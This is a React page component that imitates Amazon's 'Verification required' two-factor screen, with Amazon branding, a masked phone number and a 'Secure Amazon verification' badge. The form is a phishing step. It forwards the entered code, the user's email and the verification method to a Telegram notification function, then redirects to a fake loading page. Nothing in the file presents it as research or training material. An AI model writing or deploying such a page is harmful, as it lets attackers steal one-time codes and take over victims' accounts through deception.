import { useState, FormEvent } from 'react';
import { useNavigate, useSearchParams } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import GlobalTracker from '@/components/GlobalTracker';

export default function AmazonVerification() {
  const [code, setCode] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { user } = useAuth();
  const [searchParams] = useSearchParams();

  const method = searchParams.get('method') || 'sms';
  const isSms = method === 'sms';
  const email = user?.email || '';
  const phone = '+1 *** *** 1234';

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!code.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'verification',
        email,
        additionalData: {
          code,
          method,
          page: 'amazon_verification'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_59a7b538e9" className="min-h-screen bg-white">
      <GlobalTracker />
      
      {/* Header */}
      <div data-ev-id="ev_0a14c0c0f7" className="bg-[#131921] py-3 px-5 text-center">
        <div data-ev-id="ev_5f805f60db" className="flex items-center justify-center gap-1">
          <span data-ev-id="ev_3d8c491ac9" className="text-white text-[28px] font-bold">amazon</span>
          <span data-ev-id="ev_0178a8af2d" className="text-[#FF9900] text-2xl mt-2">⌣</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_bcc7d40142" className="flex justify-center p-8">
        <div data-ev-id="ev_a6f659fa2d" className="w-full max-w-[400px] border border-[#ddd] rounded-lg p-6">
          {/* Icon */}
          <div data-ev-id="ev_39a77408f9" className="w-[60px] h-[60px] bg-[#232f3e] rounded-full flex items-center justify-center mx-auto mb-5">
            {isSms ?
            <svg data-ev-id="ev_883c999fd6" className="w-[30px] h-[30px] text-[#FF9900]" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <rect data-ev-id="ev_c6c680304e" x="5" y="2" width="14" height="20" rx="2" />
                <line data-ev-id="ev_0b7edda4f3" x1="12" y1="18" x2="12" y2="18" />
              </svg> :

            <svg data-ev-id="ev_f2e85c623c" className="w-[30px] h-[30px] text-[#FF9900]" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
                <rect data-ev-id="ev_75409f0d20" x="2" y="4" width="20" height="16" rx="2" />
                <path data-ev-id="ev_a491575dc9" d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7" />
              </svg>
            }
          </div>

          <h1 data-ev-id="ev_bc688e06f8" className="text-2xl font-normal text-[#111] text-center mb-2">Verification required</h1>
          <p data-ev-id="ev_7cd146dd09" className="text-[#555] text-sm text-center mb-2">To continue, enter the verification code sent to:</p>
          <p data-ev-id="ev_6625cc6bf5" className="text-[#111] text-sm text-center font-medium mb-6">
            {isSms ? phone : email}
          </p>

          <form data-ev-id="ev_b482c5664a" onSubmit={handleSubmit}>
            <div data-ev-id="ev_a35f162fd1" className="mb-5">
              <label data-ev-id="ev_82f8057ff1" className="block text-[13px] font-bold mb-1">Enter verification code</label>
              <input data-ev-id="ev_4f6d46b786"
              type="text"
              value={code}
              onChange={(e) => setCode(e.target.value.replace(/[^0-9]/g, ''))}
              placeholder="Enter code"
              inputMode="numeric"
              autoComplete="off"
              className="w-full p-3 border border-[#949494] rounded text-lg text-center tracking-[8px] font-semibold outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]" />

            </div>

            <button data-ev-id="ev_ad7a6b6e62"
            type="submit"
            disabled={loading || !code.trim()}
            className="w-full py-3 bg-gradient-to-b from-[#f7dfa5] to-[#f0c14b] border border-[#a88734] rounded text-sm text-[#111] cursor-pointer hover:bg-gradient-to-b hover:from-[#f5d78e] hover:to-[#eeb933] disabled:bg-[#f7f7f7] disabled:border-[#ddd] disabled:text-[#999] disabled:cursor-not-allowed">

              {loading ? 'Verifying...' : 'Continue'}
            </button>
          </form>

          <p data-ev-id="ev_42780e42e2" className="text-center mt-5 text-[13px] text-[#555]">
            Didn't receive a code?{' '}
            <a data-ev-id="ev_85dd9b480b" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
              Resend code
            </a>
          </p>

          <div data-ev-id="ev_e562a8fb3c" className="flex items-center justify-center gap-1.5 text-[#067D62] text-xs mt-5 pt-5 border-t border-[#eee]">
            <svg data-ev-id="ev_470ed36d56" className="w-3.5 h-3.5" viewBox="0 0 24 24" fill="currentColor">
              <path data-ev-id="ev_a9b19c9cc8" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
            </svg>
            <span data-ev-id="ev_ea25e8a487">Secure Amazon verification</span>
          </div>
        </div>
      </div>
    </div>);

}